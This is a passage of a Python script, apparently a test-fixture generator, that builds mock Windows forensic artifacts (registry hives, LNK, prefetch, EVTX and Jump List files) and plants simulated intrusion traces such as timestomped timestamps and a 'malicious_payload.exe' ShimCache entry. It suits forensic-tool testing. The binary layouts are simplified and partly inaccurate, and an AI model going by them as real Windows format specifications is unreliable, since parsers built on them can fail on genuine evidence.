import os
import struct
import sys
from datetime import datetime, timezone

def filetime_from_datetime(dt):
    """Convert datetime to Windows FILETIME (64-bit integer, 100-ns intervals since Jan 1, 1601)."""
    if not dt:
        return 0
    epoch_diff = 11644473600
    us = int(dt.replace(tzinfo=timezone.utc).timestamp() + epoch_diff) * 1000000
    return us * 10

# ==========================================
# Pure Python Registry Hive Builder Helpers
# ==========================================

def pack_nk_cell(name, flags, subkey_list_offset=0, num_subkeys=0, value_list_offset=0, num_values=0, last_written=0):
    """Pack a Registry NK (Key node) cell conforming to the REGF spec."""
    name_bytes = name.encode('ascii')
    payload = struct.pack(
        '<2sH Q I I I I I I I I 7I H H',
        b'nk', flags, last_written,
        0, 0, num_subkeys, 0, subkey_list_offset, 0, num_values, value_list_offset,
        0, 0, 0, 0, 0, 0, 0, len(name_bytes), 0
    )
    payload += name_bytes
    cell_size = len(payload) + 4
    cell_size = (cell_size + 3) & ~3 # 4-byte align
    padding_bytes = b'\x00' * (cell_size - 4 - len(payload))
    return struct.pack('<i', -cell_size) + payload + padding_bytes

def pack_vk_cell(name, data_type, data_len, data_offset, flags=1):
    """Pack a Registry VK (Value node) cell conforming to the REGF spec."""
    name_bytes = name.encode('ascii')
    payload = struct.pack(
        '<2sHIIIH H',
        b'vk', len(name_bytes), data_len, data_offset, data_type, flags, 0
    )
    payload += name_bytes
    cell_size = len(payload) + 4
    cell_size = (cell_size + 3) & ~3
    padding_bytes = b'\x00' * (cell_size - 4 - len(payload))
    return struct.pack('<i', -cell_size) + payload + padding_bytes

def pack_lf_cell(entries):
    """Pack an LF (List Fast) cell containing subkey name hashes and offsets."""
    payload = struct.pack('<2sH', b'lf', len(entries))
    for nk_offset, hash_val in entries:
        payload += struct.pack('<II', nk_offset, hash_val)
    cell_size = len(payload) + 4
    cell_size = (cell_size + 3) & ~3
    padding_bytes = b'\x00' * (cell_size - 4 - len(payload))
    return struct.pack('<i', -cell_size) + payload + padding_bytes

def pack_val_list_cell(vk_offsets):
    """Pack a Value List cell containing offsets to VK cells."""
    payload = b''
    for vk_off in vk_offsets:
        payload += struct.pack('<I', vk_off)
    cell_size = len(payload) + 4
    cell_size = (cell_size + 3) & ~3
    padding_bytes = b'\x00' * (cell_size - 4 - len(payload))
    return struct.pack('<i', -cell_size) + payload + padding_bytes

def pack_data_cell(data_bytes):
    """Pack a Data cell containing raw registry values."""
    cell_size = len(data_bytes) + 4
    cell_size = (cell_size + 3) & ~3
    padding_bytes = b'\x00' * (cell_size - 4 - len(data_bytes))
    return struct.pack('<i', -cell_size) + data_bytes + padding_bytes

def create_mock_system_hive(filepath, shimcache_bytes):
    """Create a minimal SYSTEM registry hive containing HKLM\\SYSTEM\\CurrentControlSet\\Control\\Session Manager\\AppCompatCache."""
    hbin_header = struct.pack('<4sIIIIIII', b'hbin', 0, 4096, 0, 0, 0, 0, 0)
    cell_keys = [
        'root_nk', 'cs_nk', 'root_lf', 'control_nk', 'cs_lf',
        'sm_nk', 'control_lf', 'ac_nk', 'sm_lf', 'ac_val_list',
        'ac_vk', 'ac_data_cell'
    ]
    generators = {
        'root_nk': lambda off: pack_nk_cell('ROOT', 0x2c, subkey_list_offset=off.get('root_lf', 0), num_subkeys=1),
        'cs_nk': lambda off: pack_nk_cell('ControlSet001', 0x20, subkey_list_offset=off.get('cs_lf', 0), num_subkeys=1),
        'root_lf': lambda off: pack_lf_cell([(off.get('cs_nk', 0), 0x6e74726f)]),
        'control_nk': lambda off: pack_nk_cell('Control', 0x20, subkey_list_offset=off.get('control_lf', 0), num_subkeys=1),
        'cs_lf': lambda off: pack_lf_cell([(off.get('control_nk', 0), 0x6e74726f)]),
        'sm_nk': lambda off: pack_nk_cell('Session Manager', 0x20, subkey_list_offset=off.get('sm_lf', 0), num_subkeys=1),
        'control_lf': lambda off: pack_lf_cell([(off.get('sm_nk', 0), 0x73657373)]),
        'ac_nk': lambda off: pack_nk_cell('AppCompatCache', 0x20, value_list_offset=off.get('ac_val_list', 0), num_values=1),
        'sm_lf': lambda off: pack_lf_cell([(off.get('ac_nk', 0), 0x61707063)]),
        'ac_val_list': lambda off: pack_val_list_cell([off.get('ac_vk', 0)]),
        'ac_vk': lambda off: pack_vk_cell('AppCompatCache', 3, len(shimcache_bytes), off.get('ac_data_cell', 0), flags=1),
        'ac_data_cell': lambda off: pack_data_cell(shimcache_bytes)
    }
    offsets = {k: 0 for k in cell_keys}
    for _ in range(3):
        current_offset = 32
        for k in cell_keys:
            offsets[k] = current_offset
            cell_bytes = generators[k](offsets)
            current_offset += len(cell_bytes)
    hbin_data = b''
    for k in cell_keys:
        hbin_data += generators[k](offsets)
    hbin_data += b'\x00' * (4096 - len(hbin_header) - len(hbin_data))
    hbin = hbin_header + hbin_data
    regf_header = struct.pack('<4sIIQIIIII16s488sI', b'regf', 1, 1, 0, 1, 5, 0, 0, offsets['root_nk'], b'SYSTEM', b'\x00'*488, 0)
    regf_header += b'\x00' * (4096 - len(regf_header))
    os.makedirs(os.path.dirname(filepath), exist_ok=True)
    with open(filepath, 'wb') as f:
        f.write(regf_header + hbin)

def create_mock_amcache_hive(filepath, app_list):
    """Create a minimal Amcache.hve Registry hive containing Root\\InventoryApplicationFile."""
    hbin_header = struct.pack('<4sIIIIIII', b'hbin', 0, 16384, 0, 0, 0, 0, 0)
    cell_keys = ['root_nk', 'iaf_nk', 'root_lf', 'iaf_lf']
    for i, app in enumerate(app_list):
        cell_keys.extend([
            f'app_nk_{i}', f'app_val_list_{i}',
            f'app_vk_path_{i}', f'app_vk_name_{i}', f'app_vk_pub_{i}', f'app_vk_size_{i}', f'app_vk_fileid_{i}', f'app_vk_ld_{i}',
            f'app_data_path_{i}', f'app_data_name_{i}', f'app_data_pub_{i}', f'app_data_size_{i}', f'app_data_fileid_{i}'
        ])
    generators = {}
    generators['root_nk'] = lambda off: pack_nk_cell('ROOT', 0x2c, subkey_list_offset=off.get('root_lf', 0), num_subkeys=1)
    generators['iaf_nk'] = lambda off: pack_nk_cell('InventoryApplicationFile', 0x20, subkey_list_offset=off.get('iaf_lf', 0), num_subkeys=len(app_list))
    generators['root_lf'] = lambda off: pack_lf_cell([(off.get('iaf_nk', 0), 0x696e7665)])
    def make_iaf_lf(off):
        entries = []
        for j, app in enumerate(app_list):
            h_val = struct.unpack('<I', app['key_name'][:4].encode('ascii'))[0] if len(app['key_name']) >= 4 else 0
            entries.append((off.get(f'app_nk_{j}', 0), h_val))
        return pack_lf_cell(entries)
    generators['iaf_lf'] = make_iaf_lf
    for i, app in enumerate(app_list):
        def make_app_nk(off, idx=i, name=app['key_name']):
            return pack_nk_cell(name, 0x20, value_list_offset=off.get(f'app_val_list_{idx}', 0), num_values=6)
        def make_app_val_list(off, idx=i):
            return pack_val_list_cell([
                off.get(f'app_vk_path_{idx}', 0), off.get(f'app_vk_name_{idx}', 0),
                off.get(f'app_vk_pub_{idx}', 0), off.get(f'app_vk_size_{idx}', 0),
                off.get(f'app_vk_fileid_{idx}', 0), off.get(f'app_vk_ld_{idx}', 0)
            ])
        def make_app_vk_path(off, idx=i, val=app['path']):
            return pack_vk_cell('LowerCaseLongPath', 1, len(val.encode('utf-16-le'))+2, off.get(f'app_data_path_{idx}', 0), flags=1)
        def make_app_vk_name(off, idx=i, val=app['name']):
            return pack_vk_cell('Name', 1, len(val.encode('utf-16-le'))+2, off.get(f'app_data_name_{idx}', 0), flags=1)
        def make_app_vk_pub(off, idx=i, val=app['publisher']):
            return pack_vk_cell('Publisher', 1, len(val.encode('utf-16-le'))+2, off.get(f'app_data_pub_{idx}', 0), flags=1)
        def make_app_vk_size(off, idx=i, val=str(app['size'])):
            return pack_vk_cell('Size', 1, len(val.encode('utf-16-le'))+2, off.get(f'app_data_size_{idx}', 0), flags=1)
        def make_app_vk_fileid(off, idx=i, val=app['file_id']):
            return pack_vk_cell('FileId', 1, len(val.encode('utf-16-le'))+2, off.get(f'app_data_fileid_{idx}', 0), flags=1)
        def make_app_vk_ld(off, idx=i, val=app['link_date']):
            return pack_vk_cell('LinkDate', 4, 4 | 0x80000000, val, flags=1)
        def make_app_data_path(off, val=app['path']):
            return pack_data_cell(val.encode('utf-16-le') + b'\x00\x00')
        def make_app_data_name(off, val=app['name']):
            return pack_data_cell(val.encode('utf-16-le') + b'\x00\x00')
        def make_app_data_pub(off, val=app['publisher']):
            return pack_data_cell(val.encode('utf-16-le') + b'\x00\x00')
        def make_app_data_size(off, val=str(app['size'])):
            return pack_data_cell(val.encode('utf-16-le') + b'\x00\x00')
        def make_app_data_fileid(off, val=app['file_id']):
            return pack_data_cell(val.encode('utf-16-le') + b'\x00\x00')
        generators[f'app_nk_{i}'] = make_app_nk
        generators[f'app_val_list_{i}'] = make_app_val_list
        generators[f'app_vk_path_{i}'] = make_app_vk_path
        generators[f'app_vk_name_{i}'] = make_app_vk_name
        generators[f'app_vk_pub_{i}'] = make_app_vk_pub
        generators[f'app_vk_size_{i}'] = make_app_vk_size
        generators[f'app_vk_fileid_{i}'] = make_app_vk_fileid
        generators[f'app_vk_ld_{i}'] = make_app_vk_ld
        generators[f'app_data_path_{i}'] = make_app_data_path
        generators[f'app_data_name_{i}'] = make_app_data_name
        generators[f'app_data_pub_{i}'] = make_app_data_pub
        generators[f'app_data_size_{i}'] = make_app_data_size
        generators[f'app_data_fileid_{i}'] = make_app_data_fileid

    offsets = {k: 0 for k in cell_keys}
    for _ in range(3):
        current_offset = 32
        for k in cell_keys:
            offsets[k] = current_offset
            cell_bytes = generators[k](offsets)
            current_offset += len(cell_bytes)
    hbin_data = b''
    for k in cell_keys:
        hbin_data += generators[k](offsets)
    hbin_data += b'\x00' * (16384 - len(hbin_header) - len(hbin_data))
    hbin = hbin_header + hbin_data
    regf_header = struct.pack('<4sIIQIIIII16s488sI', b'regf', 1, 1, 0, 1, 5, 0, 0, offsets['root_nk'], b'AMCACHE', b'\x00'*488, 0)
    regf_header += b'\x00' * (4096 - len(regf_header))
    os.makedirs(os.path.dirname(filepath), exist_ok=True)
    with open(filepath, 'wb') as f:
        f.write(regf_header + hbin)

# ==========================================
# Core Artifact Creation Helpers
# ==========================================

def pack_shell_item(name, item_type=0x31):
    """Packs a mock directory shell item with DOS times and long Unicode name."""
    name_ascii = name[:12].upper().encode('ascii') + b'\x00'
    name_unicode = name.encode('utf-16-le') + b'\x00\x00'
    
    # 0xBEEF0004 structure containing long name
    beef_block = struct.pack('<IHH', 0xBEEF0004, 0x000c, 0x0000)
    beef_payload = b'\x00' * 14 + name_unicode
    beef_block += beef_payload
    
    payload = struct.pack('<B I IIH', item_type, 0, 0x5462, 0x5824, 0x10) + name_ascii
    if len(payload) % 2 != 0:
        payload += b'\x00'
    payload += beef_block
    
    size = len(payload) + 4
    return struct.pack('<H', size) + payload

def create_mock_lnk(filepath, target_path, creation_time, access_time, write_time, file_size, volume_serial="A1B2C3D4"):
    """Create a valid mock LNK file conforming to the MS-SHLLINK binary specification."""
    header_size = 76
    clsid = b'\x01\x14\x02\x00\x00\x00\x00\x00\xc0\x00\x00\x00\x00\x00\x00\x46'
    
    # Flags: HasTargetIDList (0x01) | HasLinkInfo (0x02) | HasRelativePath (0x08)
    flags = 0x01 | 0x02 | 0x08
    attrs = 0x20
    
    c_time = filetime_from_datetime(creation_time)
    a_time = filetime_from_datetime(access_time)
    m_time = filetime_from_datetime(write_time)
    
    header = struct.pack(
        '<I16sIIQQQIIIH10s',
        header_size, clsid, flags, attrs,
        c_time, a_time, m_time,
        file_size, 0, 1, 0, b'\x00'*10
    )

    # Shell ID list
    parts = target_path.split('\\')
    item_list = b''
    for part in parts:
        if part:
            if ':' in part:
                item_list += pack_shell_item(part, 0x1f)
            else:
                item_list += pack_shell_item(part, 0x31)
    # Terminal block
    item_list += b'\x00\x00'
    shell_id_list = struct.pack('<H', len(item_list)) + item_list

    # LinkInfo
    target_path_bytes = target_path.encode('ascii')
    local_base_path = target_path_bytes + b'\x00'
    
    vol_size = 16
    vol_type = 3
    vol_serial_val = int(volume_serial, 16)
    volume_id = struct.pack('<IIII', vol_size, vol_type, vol_serial_val, 16)
    volume_id += b'\x00\x00\x00\x00'
    
    link_info_header_size = 28
    volume_id_offset = 28
    local_base_path_offset = volume_id_offset + len(volume_id)
    common_path_suffix_offset = local_base_path_offset + len(local_base_path)
    common_path_suffix = b'\x00'
    
    link_info_size = common_path_suffix_offset + len(common_path_suffix)
    
    link_info = struct.pack(
        '<IIIIIII',
        link_info_size, link_info_header_size, 1,
        volume_id_offset, local_base_path_offset, 0, common_path_suffix_offset
    )
    link_info += volume_id + local_base_path + common_path_suffix

    # RelPath
    rel_path = f".\\\\{os.path.basename(target_path)}".encode('ascii')
    string_data = struct.pack('<H', len(rel_path)) + rel_path

    # Extra Data Blocks (TrackerDataBlock)
    tracker_sig = 0xA0000003
    tracker_size = 96
    # Target GUID ends with mock MAC Address 00:0C:29:12:34:56
    mock_guid = b'\x00'*10 + b'\x00\x0c\x29\x12\x34\x56'
    tracker_block = struct.pack('<II I I 16s 16s 16s 16s', tracker_size, tracker_sig, 96, 3, b'FORENSIC-HOST\x00\x00\x00', mock_guid, b'\x00'*16, b'\x00'*16)

    os.makedirs(os.path.dirname(filepath), exist_ok=True)
    with open(filepath, 'wb') as f:
        f.write(header + shell_id_list + link_info + string_data + tracker_block)

def create_mock_prefetch(filepath, exe_name, run_count, run_times, loaded_files):
    """Create a valid uncompressed SCCA prefetch file (Version 30)."""
    version = 30
    signature = b'SCCA'
    reserved1 = 0
    name_buf = exe_name.encode('utf-16-le')[:58] + b'\x00' * (60 - len(exe_name.encode('utf-16-le')[:58]))
    pf_hash = 0x11223344
    
    file_metrics_offset = 212
    num_metrics = len(loaded_files)
    trace_chains_offset = 0
    num_trace_chains = 0
    
    metrics_size = num_metrics * 32
    strings_offset = file_metrics_offset + metrics_size
    
    strings_table = b''
    string_ptrs = []
    for f_path in loaded_files:
        ptr = len(strings_table)
        string_ptrs.append(ptr)
        strings_table += f_path.encode('utf-16-le') + b'\x00\x00'
        
    strings_size = len(strings_table)
    
    volume_info_offset = strings_offset + strings_size
    num_volumes = 1
    # 96 bytes volume block + directory strings size
    # Let's pack mock directory paths: "\DEVICE\HARDDISKVOLUME1\WINDOWS"
    mock_dirs = [r"\DEVICE\HARDDISKVOLUME1\WINDOWS"]
    dir_table = b''
    for d in mock_dirs:
        d_bytes = d.encode('utf-16-le') + b'\x00\x00'
        dir_table += struct.pack('<H', len(d_bytes)//2 - 1) + d_bytes
        
    vol_entry_size = 96
    volume_info_size = vol_entry_size + len(dir_table)
    
    header = struct.pack('<I4sII60sII', version, signature, reserved1, 0, name_buf, pf_hash, 0)
    file_info = struct.pack('<IIIIIIIII', file_metrics_offset, num_metrics, trace_chains_offset, num_trace_chains, strings_offset, strings_size, volume_info_offset, num_volumes, volume_info_size)
    
    padding1 = b'\x00' * (128 - 84 - len(file_info))
    
    run_times_buf = b''
    for i in range(8):
        if i < len(run_times):
            run_times_buf += struct.pack('<Q', filetime_from_datetime(run_times[i]))
        else:
            run_times_buf += struct.pack('<Q', 0)
            
    padding2 = b'\x00' * (208 - 128 - len(run_times_buf))
    run_count_buf = struct.pack('<I', run_count)
    
    metrics_buf = b''
    for i in range(num_metrics):
        metrics_buf += struct.pack('<IIIIIIII', 0, 0, string_ptrs[i], len(loaded_files[i]), 0, 0, 0, 0)
        
    # Pack Volume Info Block
    dev_path = r"\DEVICE\HARDDISKVOLUME1"
    dev_path_bytes = dev_path.encode('utf-16-le')
    dev_path_offset = 28 # immediately after the 28-byte volume fields
    
    vol_header = struct.pack(
        '<II Q I I I',
        dev_path_offset, len(dev_path_bytes)//2, filetime_from_datetime(datetime.now(timezone.utc)),
        0x12345678, dev_path_offset + len(dev_path_bytes), len(mock_dirs)
    )
    
    volume_info_payload = vol_header + dev_path_bytes + dir_table
    # Align to chunk size
    volume_info_payload += b'\x00' * (volume_info_size - len(volume_info_payload))
        
    uncompressed_data = (
        header + file_info + padding1 + run_times_buf + 
        padding2 + run_count_buf + b'\x00'*4 + metrics_buf + strings_table + volume_info_payload
    )
    
    uncompressed_data = (
        uncompressed_data[:12] + 
        struct.pack('<I', len(uncompressed_data)) + 
        uncompressed_data[16:]
    )
    
    os.makedirs(os.path.dirname(filepath), exist_ok=True)
    with open(filepath, 'wb') as f:
        f.write(uncompressed_data)

def create_mock_shimcache_blob(entries_list):
    """Serialize a list of entries into a Windows 10 '10ts' AppCompatCache binary blob."""
    header = struct.pack('<4sII36s', b'10ts', 0, len(entries_list), b'\x00'*36)
    entries_buf = b''
    for entry in entries_list:
        path_bytes = entry['path'].encode('utf-16-le')
        path_len = len(path_bytes)
        meta_size = 8 + 8 + 4
        record_size = 4 + 4 + 4 + 2 + path_len + meta_size
        rec = struct.pack('<4sIIH', b'10ts', 0, record_size, path_len)
        rec += path_bytes
        rec += struct.pack('<Q', filetime_from_datetime(entry['last_modified']))
        rec += struct.pack('<Q', entry.get('size', 0))
        rec += struct.pack('<I', 1)
        entries_buf += rec
    return header + entries_buf

def create_mock_ntuser_hive(filepath, commands, typed_paths, shell_folders):
    """Create a mock NTUSER.DAT registry hive containing UserAssist, RunMRU, TypedPaths, and Shellbags."""
    hbin_header = struct.pack('<4sIIIIIII', b'hbin', 0, 16384, 0, 0, 0, 0, 0)
    
    # We compile the keys sequentially:
    cell_keys = [
        'root_nk', 'software_nk', 'root_lf', 'ms_nk', 'software_lf',
        'win_nk', 'ms_lf', 'cv_nk', 'win_lf', 'explorer_nk',
        'cv_lf', 'runmru_nk', 'typed_nk', 'shell_nk', 'bagmru_nk',
        'explorer_lf', 'bagmru_lf'
    ]
    
    # Dynamic command val list
    for i, cmd in enumerate(commands):
        cell_keys.extend([f'mru_vk_{i}', f'mru_data_{i}'])
    cell_keys.append('mru_vk_list')
    cell_keys.append('mru_list_vk')
    cell_keys.append('mru_list_data')
    
    # Dynamic typed paths list
    for i, tp in enumerate(typed_paths):
        cell_keys.extend([f'tp_vk_{i}', f'tp_data_{i}'])
    cell_keys.append('tp_vk_list')

    # Dynamic Shellbags (subkeys of BagMRU)
    for i, sf in enumerate(shell_folders):
        cell_keys.extend([f'bag_nk_{i}', f'bag_vk_{i}', f'bag_data_{i}', f'bag_val_list_{i}'])
    cell_keys.append('bag_lf_list')

    generators = {
        'root_nk': lambda off: pack_nk_cell('ROOT', 0x2c, subkey_list_offset=off.get('root_lf', 0), num_subkeys=1),
        'software_nk': lambda off: pack_nk_cell('Software', 0x20, subkey_list_offset=off.get('software_lf', 0), num_subkeys=1),
        'root_lf': lambda off: pack_lf_cell([(off.get('software_nk', 0), 0x736f6674)]),
        'ms_nk': lambda off: pack_nk_cell('Microsoft', 0x20, subkey_list_offset=off.get('ms_lf', 0), num_subkeys=1),
        'software_lf': lambda off: pack_lf_cell([(off.get('ms_nk', 0), 0x6d696372)]),
        'win_nk': lambda off: pack_nk_cell('Windows', 0x20, subkey_list_offset=off.get('win_lf', 0), num_subkeys=1),
        'ms_lf': lambda off: pack_lf_cell([(off.get('win_nk', 0), 0x77696e64)]),
        'cv_nk': lambda off: pack_nk_cell('CurrentVersion', 0x20, subkey_list_offset=off.get('cv_lf', 0), num_subkeys=1),
        'win_lf': lambda off: pack_lf_cell([(off.get('cv_nk', 0), 0x63757272)]),
        'explorer_nk': lambda off: pack_nk_cell('Explorer', 0x20, subkey_list_offset=off.get('explorer_lf', 0), num_subkeys=3),
        'cv_lf': lambda off: pack_lf_cell([(off.get('explorer_nk', 0), 0x6578706c)]),
        
        'runmru_nk': lambda off: pack_nk_cell('RunMRU', 0x20, value_list_offset=off.get('mru_vk_list', 0), num_values=len(commands)+1, last_written=filetime_from_datetime(datetime.now(timezone.utc))),
        'typed_nk': lambda off: pack_nk_cell('TypedPaths', 0x20, value_list_offset=off.get('tp_vk_list', 0), num_values=len(typed_paths), last_written=filetime_from_datetime(datetime.now(timezone.utc))),
        'shell_nk': lambda off: pack_nk_cell('Shell', 0x20, subkey_list_offset=off.get('bagmru_lf', 0), num_subkeys=1),
        'bagmru_nk': lambda off: pack_nk_cell('BagMRU', 0x20, subkey_list_offset=off.get('bag_lf_list', 0), num_subkeys=len(shell_folders), value_list_offset=off.get('bag_val_list_0', 0), num_values=len(shell_folders)),
        
        'explorer_lf': lambda off: pack_lf_cell([
            (off.get('runmru_nk', 0), 0x72756e6d),
            (off.get('typed_nk', 0), 0x74797065),
            (off.get('shell_nk', 0), 0x7368656c)
        ]),
        'bagmru_lf': lambda off: pack_lf_cell([(off.get('bagmru_nk', 0), 0x6261676d)]),
    }

    # RunMRU generators
    mru_list_chars = "".join([chr(97 + k) for k in range(len(commands))])
    generators['mru_list_vk'] = lambda off: pack_vk_cell('MRUList', 1, len(mru_list_chars)+1, off.get('mru_list_data', 0), flags=1)
    generators['mru_list_data'] = lambda off: pack_data_cell(mru_list_chars.encode('ascii') + b'\x00')
    
    for i, cmd in enumerate(commands):
        def make_mru_vk(off, idx=i):
            return pack_vk_cell(chr(97+idx), 1, len(commands[idx])+1, off.get(f'mru_data_{idx}', 0), flags=1)
        def make_mru_data(off, idx=i):
            return pack_data_cell(commands[idx].encode('ascii') + b'\x00')
        generators[f'mru_vk_{i}'] = make_mru_vk
        generators[f'mru_data_{i}'] = make_mru_data

    def make_mru_vk_list(off):
        vk_offs = [off.get('mru_list_vk', 0)]
        for k in range(len(commands)):
            vk_offs.append(off.get(f'mru_vk_{k}', 0))
        return pack_val_list_cell(vk_offs)
    generators['mru_vk_list'] = make_mru_vk_list

    # TypedPaths generators
    for i, tp in enumerate(typed_paths):
        def make_tp_vk(off, idx=i):
            return pack_vk_cell(f'url{idx+1}', 1, len(typed_paths[idx])+1, off.get(f'tp_data_{idx}', 0), flags=1)
        def make_tp_data(off, idx=i):
            return pack_data_cell(typed_paths[idx].encode('ascii') + b'\x00')
        generators[f'tp_vk_{i}'] = make_tp_vk
        generators[f'tp_data_{i}'] = make_tp_data

    def make_tp_vk_list(off):
        vk_offs = []
        for k in range(len(typed_paths)):
            vk_offs.append(off.get(f'tp_vk_{k}', 0))
        return pack_val_list_cell(vk_offs)
    generators['tp_vk_list'] = make_tp_vk_list

    # Shellbags generators
    for i, sf in enumerate(shell_folders):
        def make_bag_nk(off, idx=i):
            # Nested subkey within BagMRU
            return pack_nk_cell(str(idx), 0x20, last_written=filetime_from_datetime(datetime.now(timezone.utc)))
        def make_bag_vk(off, idx=i):
            # Mapped numerical value containing binary shell item target path
            shell_item_data = pack_shell_item(shell_folders[idx])
            return pack_vk_cell(str(idx), 3, len(shell_item_data), off.get(f'bag_data_{idx}', 0), flags=1)
        def make_bag_data(off, idx=i):
            shell_item_data = pack_shell_item(shell_folders[idx])
            return pack_data_cell(shell_item_data)
        def make_bag_val_list(off, idx=i):
            return pack_val_list_cell([off.get(f'bag_vk_{idx}', 0)])
            
        generators[f'bag_nk_{i}'] = make_bag_nk
        generators[f'bag_vk_{i}'] = make_bag_vk
        generators[f'bag_data_{i}'] = make_bag_data
        generators[f'bag_val_list_{i}'] = make_bag_val_list

    def make_bag_lf_list(off):
        entries = []
        for k in range(len(shell_folders)):
            entries.append((off.get(f'bag_nk_{k}', 0), k))
        return pack_lf_cell(entries)
    generators['bag_lf_list'] = make_bag_lf_list

    # Relaxation
    offsets = {k: 0 for k in cell_keys}
    for _ in range(3):
        current_offset = 32
        for k in cell_keys:
            offsets[k] = current_offset
            cell_bytes = generators[k](offsets)
            current_offset += len(cell_bytes)
    hbin_data = b''
    for k in cell_keys:
        hbin_data += generators[k](offsets)
    hbin_data += b'\x00' * (16384 - len(hbin_header) - len(hbin_data))
    hbin = hbin_header + hbin_data
    regf_header = struct.pack('<4sIIQIIIII16s488sI', b'regf', 1, 1, 0, 1, 5, 0, 0, offsets['root_nk'], b'NTUSER', b'\x00'*488, 0)
    regf_header += b'\x00' * (4096 - len(regf_header))
    os.makedirs(os.path.dirname(filepath), exist_ok=True)
    with open(filepath, 'wb') as f:
        f.write(regf_header + hbin)

# ==========================================
# Mock EVTX log writer
# ==========================================

def create_mock_evtx(filepath, records):
    """Creates a binary mock EVTX Event Log file containing mock chunk, name tables and records."""
    header = struct.pack(
        '<8sQQQIIHHHHI',
        b'ElfFile\x00', 0, 0, len(records)+1, 4096, 3, 1, 0, 0, 0, 0
    )
    header += b'\x00' * (4096 - len(header))

    # Single chunk data
    chunk = bytearray(65536)
    struct.pack_into(
        '<8sQQQQIIIIII',
        chunk, 0,
        b'elfchnd\x00', 1, len(records), 1, len(records), 512, 65536, 512, 0, 0, 0
    )

    # Name Strings table within chunk
    # Offsets: Provider=1000, EventID=1040, Channel=1080, Computer=1120, SubjectUserName=1160, TargetUserName=1200
    names = {
        1000: "Microsoft-Windows-Security-Auditing",
        1040: "EventID",
        1080: "Security",
        1120: "FORENSIC-HOST",
        1160: "SubjectUserName",
        1200: "TargetUserName"
    }
    for offset, name in names.items():
        name_bytes = name.encode('utf-16-le') + b'\x00\x00'
        struct.pack_into(
            '<IHH',
            chunk, offset,
            0, 0, len(name_bytes)//2 - 1
        )
        chunk[offset+8:offset+8+len(name_bytes)] = name_bytes

    # Parse and serialize records at offset 512
    rec_offset = 512
    for r_idx, rec in enumerate(records):
        ev_id = rec['event_id']
        timestamp = rec['timestamp']
        comp = rec.get('computer', 'FORENSIC-HOST')
        user = rec.get('user', 'ForensicAnalyst')
        script = rec.get('script', '')

        # Build substitutions values array
        vals = ["Microsoft-Windows-Security-Auditing", ev_id, "Security", comp, user, script]
        desc_buf = b''
        val_buf = b''
        for v in vals:
            if isinstance(v, int):
                desc_buf += struct.pack('<HH', 4, 0x08)
                val_buf += struct.pack('<I', v)
            elif isinstance(v, str):
                v_bytes = v.encode('utf-16-le') + b'\x00\x00'
                desc_buf += struct.pack('<HH', len(v_bytes), 0x01)
                val_buf += struct.pack('<H', len(v_bytes)//2) + v_bytes
            else:
                desc_buf += struct.pack('<HH', 0, 0x00)

        payload = b'\x0f\x0c' + b'\x00' * 9
        payload += struct.pack('<I', len(vals)) + desc_buf + val_buf
        
        # Add fallback string matches for scanner
        payload += f"EventID\x00{ev_id}\x00Computer\x00{comp}\x00Provider\x00Auditing\x00".encode('utf-16-le')
        if script:
            payload += f"ScriptBlockText\x00{script}\x00".encode('utf-16-le')

        rec_size = len(payload) + 24 + 4
        rec_size = (rec_size + 3) & ~3 # 4-byte align
        
        # trailing size field
        trail = struct.pack('<I', rec_size)
        payload_padding = b'\x00' * (rec_size - 24 - 4 - len(payload))
        
        rec_header = struct.pack('<4sIQQ', b'**\x00\x00', rec_size, r_idx+1, filetime_from_datetime(timestamp))
        
        chunk[rec_offset : rec_offset+rec_size] = rec_header + payload + payload_padding + trail
        rec_offset += rec_size

    # Save to file
    os.makedirs(os.path.dirname(filepath), exist_ok=True)
    with open(filepath, 'wb') as f:
        f.write(header + chunk)

def create_mock_destlist_stream(entries):
    """Serialize a Jump List DestList stream."""
    version = 3
    num_entries = len(entries)
    header = struct.pack(
        '<IIIIQ I',
        version, num_entries, 0, num_entries, 0, 0
    )
    header += b'\x00' * (32 - len(header))
    
    entries_buf = b''
    for idx, e in enumerate(entries):
        path_bytes = e['path'].encode('utf-16-le')
        path_len = len(path_bytes)//2
        
        entry = struct.pack(
            '<72s Q I 20s I 12s I H H',
            b'\x00'*72, filetime_from_datetime(e['last_mod']), 0, b'\x00'*20, idx+1, b'\x00'*12, e['access_count'], 0, path_len
        )
        entry += path_bytes
        entries_buf += entry
        
    return header + entries_buf

# ==========================================
# Main Mock File Generator Execution
# ==========================================

def main():
    print("[+] Generating mock Windows forensic filesystem...")
    mock_root = os.path.abspath(os.path.join(os.path.dirname(__file__), "mock_root"))
    print(f"[+] Mock Root path: {mock_root}")
    
    pf_dir = os.path.join(mock_root, "Windows", "Prefetch")
    am_dir = os.path.join(mock_root, "Windows", "appcompat", "Programs")
    sys_dir = os.path.join(mock_root, "Windows", "System32", "config")
    logs_dir = os.path.join(mock_root, "Windows", "System32", "winevt", "Logs")
    user_dir = os.path.join(mock_root, "Users", "ForensicAnalyst")
    recent_dir = os.path.join(user_dir, "AppData", "Roaming", "Microsoft", "Windows", "Recent")
    auto_dest_dir = os.path.join(recent_dir, "AutomaticDestinations")
    custom_dest_dir = os.path.join(recent_dir, "CustomDestinations")
    
    t_now = datetime.now(timezone.utc)
    t1 = datetime(2026, 6, 1, 10, 0, 0, tzinfo=timezone.utc)
    t2 = datetime(2026, 6, 2, 14, 30, 0, tzinfo=timezone.utc)
    t3 = datetime(2026, 6, 3, 9, 15, 0, tzinfo=timezone.utc)

    # 1. Create Mock LNK file (With timestomping! Creation > Modification)
    target_exe = r"C:\Windows\System32\cmd.exe"
    lnk_path = os.path.join(recent_dir, "CommandPrompt.lnk")
    # Timestomping: t3 (creation) is newer than t2 (modification)!
    create_mock_lnk(lnk_path, target_exe, t3, t2, t2, 280000, volume_serial="94C0FFEE")
    print(f"[+] Created mock LNK file: {lnk_path}")

    # 2. Create Mock Prefetch file
    pf_path = os.path.join(pf_dir, "CMD.EXE-1A2B3C4D.pf")
    create_mock_prefetch(pf_path, "CMD.EXE", 24, [t3, t2, t1], [
        r"\DEVICE\HARDDISKVOLUME1\WINDOWS\SYSTEM32\CMD.EXE",
        r"\DEVICE\HARDDISKVOLUME1\WINDOWS\SYSTEM32\KERNEL32.DLL"
    ])
    print(f"[+] Created mock Prefetch file: {pf_path}")

    # 3. Create Mock Shimcache SYSTEM Hive
    shim_entries = [
        {'path': r'\??\C:\Windows\System32\cmd.exe', 'last_modified': t3, 'size': 280000},
        {'path': r'\??\C:\Users\ForensicAnalyst\AppData\Local\Temp\malicious_payload.exe', 'last_modified': t2, 'size': 54000},
